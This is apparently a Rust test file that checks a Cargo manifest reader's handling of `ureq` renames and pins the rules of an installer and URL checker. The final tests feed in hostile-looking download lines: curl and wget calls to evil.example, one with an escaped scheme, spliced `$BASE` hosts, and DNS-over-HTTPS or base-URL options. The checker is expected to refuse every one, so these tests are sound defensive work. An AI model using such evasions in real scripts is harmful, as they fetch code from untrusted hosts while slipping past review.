//! The tests of #1895: the dependency rename reader follows every spelling cargo accepts for a rename of `ureq`, and the
//! pins at the end kill the mutants of the installer, option and key rules the review of #1889 found surviving.

use super::deps::renames_in;
use super::fetch_lines::{Scope, document_problems, option_problems};
use super::installer::{GITHUB_HOSTS, installer_problems};
use super::{holes, jev_http_problems_of, repo};

/// `ureq` renamed to `web`, each spelling confirmed by `cargo tree` to rename the crate: the dependency text that follows
/// the features of a manifest whose default build turns on `dep:web`, and the workspace manifest it inherits from.
const SPELLINGS: &[(&str, &str)] = &[
    (
        "[dependencies]\nweb = { package = '''ureq''', optional = true }",
        "",
    ),
    (
        "[dependencies]\nweb = { package = \"\"\"ureq\"\"\", optional = true }",
        "",
    ),
    (
        "[dependencies]\nweb = { note = \" package = 'x'\", package = \"ureq\", optional = true }",
        "",
    ),
    (
        "[dependencies]\nweb = { note = ', package = \"x\"', package = \"ureq\", optional = true }",
        "",
    ),
    (
        "[dependencies] # comment\nweb = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "[\"dependencies\"]\nweb = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "['dependencies']\nweb = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "[dependencies . web]\npackage = \"ureq\"\noptional = true",
        "",
    ),
    (
        "[ dependencies ]\nweb = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "[target.'cfg(unix)']\ndependencies.web = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "dependencies.web = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "dependencies.web.package = \"ureq\"\ndependencies.web.optional = true",
        "",
    ),
    (
        "\"dependencies\".web = { package = \"ureq\", optional = true }",
        "",
    ),
    (
        "dependencies = { web = { package = \"ureq\", optional = true } }",
        "",
    ),
    (
        "[dependencies]\nweb = { \"package\" = \"ureq\", optional = true }",
        "",
    ),
    (
        "[dependencies]\nweb = { 'package' = 'ureq', optional = true }",
        "",
    ),
    (
        "[dependencies]\nweb = { package = \"ureq\" } # package = \"x\"",
        "",
    ),
    (
        "[dependencies]\nweb.package = '''ureq'''\nweb.optional = true",
        "",
    ),
    (
        "[target.'cfg(unix)'.dependencies.web]\npackage = \"ureq\"\noptional = true",
        "",
    ),
    (
        "[dependencies]\nweb = { workspace = true, optional = true }",
        "[workspace]\ndependencies.web = { package = \"ureq\", version = \"3\" }\n",
    ),
    (
        "[dependencies]\nweb = { workspace = true, optional = true }",
        "[ workspace . dependencies ]\nweb = { package = '''ureq''', version = \"3\" }\n",
    ),
    // TOML 1.1: an inline table over several lines, with or without a trailing comma, comments and arrays inside
    (
        "[dependencies]\nweb = {\n  version = \"3\", default-features = false,\n  package = \"ureq\"\n}",
        "",
    ),
    (
        "[dependencies]\nweb = { version = \"3\",\n  default-features = false,\n  package = \"ureq\" }",
        "",
    ),
    (
        "[dependencies]\nweb = {\n  version = \"3\", # a note\n  features = [\n    \"gzip\",\n  ],\n  package = \"ureq\",\n}",
        "",
    ),
    (
        "[dependencies.web]\nfeatures = [\n  \"gzip\",\n  \"json\",\n]\npackage = \"ureq\"",
        "",
    ),
    (
        "[dependencies]\nweb = { note = \"a\\\"b\", package = \"ureq\" }",
        "",
    ),
    ("dependencies = { web.package = \"ureq\" }", ""),
    ("[[dependencies]]\nweb = { package = \"ureq\" }", ""),
    (
        "[dependencies]\n# package = \"x\"\nweb = { package = \"ureq\" }",
        "",
    ),
];

/// The manifest of a case: a spelling that opens with a header follows the features and the plain `ureq` dependency, one
/// that does not (a key of the root table) stands first, before any header.
fn manifest(dependency: &str) -> String {
    let features =
        holes::UREQ_FEATURES.replace("default = [\"cli\"]", "default = [\"cli\", \"dep:web\"]");
    if dependency.starts_with('[') {
        format!("{features}{}\n{dependency}\n", holes::UREQ_DEPENDENCY)
    } else {
        format!("{dependency}\n{features}{}", holes::UREQ_DEPENDENCY)
    }
}

/// Every spelling renames `ureq` to `web`, so a default build that turns on `dep:web` is refused.
#[test]
fn every_toml_spelling_of_a_ureq_rename_is_followed() {
    for (dependency, workspace) in SPELLINGS {
        let toml = manifest(dependency);
        let (own, unread) = renames_in(&toml);
        let (inherited, unread_ws) = renames_in(workspace);
        let found = own.get("web").or_else(|| inherited.get("web"));
        assert_eq!(
            found.map(String::as_str),
            Some("ureq"),
            "not followed: {dependency}"
        );
        assert!(
            unread.is_empty() && unread_ws.is_empty(),
            "unread: {unread:?} {unread_ws:?}"
        );
        let problems = jev_http_problems_of(&toml, workspace);
        assert!(
            problems
                .iter()
                .any(|p| p.contains("turns on the Jev HTTP client")),
            "accepted: {dependency}"
        );
    }
}

/// A renamed crate that is not `ureq`, and strings that only look like a rename, stay accepted and read.
#[test]
fn look_alikes_are_not_renames() {
    let toml = "[dependencies]\nweb = { note = \" package = 'ureq'\", version = \"3\" }\njson = { package = \"serde_json\" }\n";
    let (renames, unread) = renames_in(toml);
    assert!(unread.is_empty(), "{unread:?}");
    assert_eq!(renames.get("json").map(String::as_str), Some("serde_json"));
    assert!(!renames.contains_key("web"));
    let other = "[package]\nname = \"x\"\ndescription = \"package = 'ureq'\"\n[features]\ndependencies = [\"a\"]\n";
    assert_eq!(renames_in(other), (Default::default(), vec![]));
}

/// A spelling the reader does not decode is reported, never skipped.
#[test]
fn an_unreadable_rename_is_reported() {
    let unreadable = [
        "[dependencies]\nweb = { package = \"u\\u0072eq\" }",
        "[dependencies.\"we\\u0062\"]\npackage = \"ureq\"",
        "[dependencies]\n\"we\\u0062\" = { package = \"ureq\" }",
        "[dependencies]\nweb = { \"pack\\u0061ge\" = \"ureq\" }",
        "[\"depend\\u0065ncies\"]\nweb = { package = \"ureq\" }",
        "[dependencies]\nweb = { package = \"\"\"ur\\\neq\"\"\" }",
        "[dependencies]\nweb = { package = 5 }",
        "[dependencies]\nweb.package = [\"ureq\"]",
        "[dependencies.we b]\npackage = \"ureq\"",
        "[dependencies]\n\"\"\"web\"\"\" = { package = \"ureq\" }",
        "[dependencies]\nweb = { package = \"ureq\" ",
        "[dependencies]\nweb = { package = \"ureq }",
        // left open at the end of the file: a table or array that is never finished is reported, never dropped
        "[dependencies]\nweb = {",
        "[dependencies]\nweb = {\n  package = \"ureq\"",
        "[dependencies]\nweb = { version = \"3\",",
        "[dependencies]\nweb = {\n  version = \"3\"",
        "[dependencies]\nweb = [",
        "[dependencies]\nweb = {\n  features = [\"a\",\n",
        // not TOML, so not read as a rename
        "[dependencies]\nweb = { version = 3 package = \"ureq\" }",
        "[dependencies]\n\"\" = { package = \"ureq\" }",
        "[dependencies]\n= { package = \"ureq\" }",
        "[dependencies] junk\nweb = { package = \"ureq\" }",
        "\"depend\\u0065ncies\".web = { package = \"ureq\" }",
    ];
    for toml in unreadable {
        assert!(!renames_in(toml).1.is_empty(), "skipped: {toml}");
    }
}

/// Mutant pins of #1895: the option, url and installer rules the review of #1889 found unpinned.
#[test]
fn the_option_and_url_rules_are_pinned() {
    // `--doh-` and `--unix-socket` (curl), `-B` (wget)
    for line in [
        "curl --doh-url https://x.example/dns https://github.com/x",
        "curl --unix-socket /tmp/s https://github.com/x",
        "wget -B http://x.example https://github.com/x",
        "wget -qB x https://github.com/x",
    ] {
        assert!(!option_problems(line).is_empty(), "accepted: {line}");
    }
    // a backslash straight after a scheme hides what follows from the check
    let scope = Scope {
        path: "planted",
        hosts: GITHUB_HOSTS,
        loopback: false,
        whole: true,
    };
    assert!(!document_problems("curl -fsSL https\\:\\/\\/evil.example/x\n", &scope).is_empty());
    assert!(!document_problems("x=https\\:\\/\\/evil.example/x\n", &scope).is_empty());
    // `"$BASE.` is a variable named BASE followed by a dot, not `$BASE/`
    let script = std::fs::read_to_string(repo("install/install.sh")).unwrap();
    for bad in [
        "fetch \"$BASE.evil.example/x\" \"$tmp/x\"",
        "fetch \"$BASE\" \"$tmp/x\"",
        "fetch_stdout \"$BASE:80/x\"",
    ] {
        assert!(
            !installer_problems(&format!("{script}{bad}\n")).is_empty(),
            "accepted: {bad}"
        );
    }
}

/// Pins for the reader: a comment inside a table hides a `package` after it, a note that only looks like a rename stays one,
/// and a multi-line array in a table that is not a rename is read without a report.
#[test]
fn the_reader_keeps_its_place() {
    let decoy = "[dependencies]\nweb = { a = true # note, package = \"ureq\"\n}\n";
    assert_eq!(renames_in(decoy), (Default::default(), vec![]));
    let tight = "[dependencies]\nweb = { a = 1# note, package = \"ureq\"\n}\n";
    assert_eq!(renames_in(tight), (Default::default(), vec![]));
    let legit = "[dependencies]\nserde = { version = \"1\", features = [\n  \"derive\",\n  \"rc\",\n] }\n[dependencies.rand]\nversion = \"1\"\nfeatures = [\n  \"std\",\n]\n";
    assert_eq!(renames_in(legit), (Default::default(), vec![]));
    let two = "[dependencies]\nweb = { package = \"ureq\" }\n[dependencies.json]\npackage = \"serde_json\"\n";
    let (renames, unread) = renames_in(two);
    assert!(unread.is_empty());
    assert_eq!(renames.len(), 2);
    // a statement that took more lines and failed does not hide the headers after it
    let after = "[dependencies]\nweb = {\n[dependencies.x]\npackage = \"ureq\"\n";
    let (renames, unread) = renames_in(after);
    assert!(!unread.is_empty());
    assert_eq!(renames.get("x").map(String::as_str), Some("ureq"));
}
